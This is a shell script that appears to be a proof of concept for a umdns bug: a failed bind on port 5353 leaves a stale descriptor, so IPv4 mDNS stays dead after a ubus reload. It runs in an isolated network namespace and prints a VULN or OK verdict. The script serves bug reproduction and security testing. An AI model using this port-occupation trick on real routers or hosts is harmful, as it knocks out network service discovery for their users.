#!/bin/sh
# F1 PoC: stale fd after failed bind survives reload -> IPv4 mDNS stays dead.
# Arg1 = umdns binary. Prints VERDICT.
set -u
UMDNS=$1
NS=umdnsf1
UBUSD=$HOME/aob/ubus/b/ubusd
UBUS=$HOME/aob/ubus/b/ubus
export LD_LIBRARY_PATH=$HOME/aob/libubox/b:$HOME/aob/ubus/b
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:exitcode=0
R="sudo ip netns exec $NS"
sudo ip netns pids $NS 2>/dev/null | xargs -r sudo kill -9 2>/dev/null
sudo ip netns del $NS 2>/dev/null; sudo rm -f /var/run/ubus/ubus.sock
sudo ip netns add $NS
$R ip link set lo up
$R ip link add d0 type dummy; $R ip addr add 10.9.9.1/24 dev d0; $R ip link set d0 up
$R sh -c "LD_LIBRARY_PATH=$LD_LIBRARY_PATH $UBUSD >/tmp/ubusd.log 2>&1 </dev/null &"; sleep 1
# occupy 5353 (plain)
$R sh -c "python3 $HOME/aob/umdns-real/occupy5353.py >/tmp/occ.log 2>&1 &"
sleep 1; grep -q OCCUPIER_READY /tmp/occ.log && echo "[setup] 5353 occupied" || echo "[setup] occupier FAILED"
# start umdns, try to add d0 (MC bind will fail)
$R sh -c "LD_LIBRARY_PATH=$LD_LIBRARY_PATH ASAN_OPTIONS=$ASAN_OPTIONS $UMDNS -d -i d0 >/tmp/f1_umdns.log 2>&1 &"
sleep 2
echo "[phase1] after start with 5353 busy, umdns IPv4 5353 socket:"; $R ss -ulnp 2>/dev/null | grep -E "0.0.0.0:5353" | grep -o "umdns[^,]*" || echo "  (none - expected, bind failed)"
# release 5353
$R pkill -f occupy5353.py; sleep 1; echo "[phase2] 5353 released"
# reload d0 via ubus (the procd flow)
$R sh -c "LD_LIBRARY_PATH=$LD_LIBRARY_PATH $UBUS call umdns set_config \"{\\\"interfaces\\\":[\\\"d0\\\"]}\"" 2>/tmp/reload.err && echo "[phase3] reload called" || { echo "[phase3] reload FAILED:"; cat /tmp/reload.err; }
sleep 2
echo "[phase4] after release+reload, umdns IPv4 5353 socket:"
V4=$($R ss -ulnp 2>/dev/null | grep -E "0.0.0.0:5353" | grep -c umdns)
V6=$($R ss -ulnp 2>/dev/null | grep -E "\[::\]:5353|:::5353" | grep -c umdns)
$R ss -ulnp 2>/dev/null | grep 5353 | sed "s/^/   /"
echo "METRIC v4_listening $V4"
echo "METRIC v6_listening $V6"
echo "----"
if [ "$V4" -ge 1 ]; then echo "VERDICT: OK (umdns listening on IPv4 5353 after reload)"; else echo "VERDICT: VULN (umdns NOT listening on IPv4 5353 after reload; v6_present=$V6)"; fi
# cleanup
sudo ip netns pids $NS 2>/dev/null | xargs -r sudo kill -9 2>/dev/null
sudo ip netns del $NS 2>/dev/null; sudo rm -f /var/run/ubus/ubus.sock
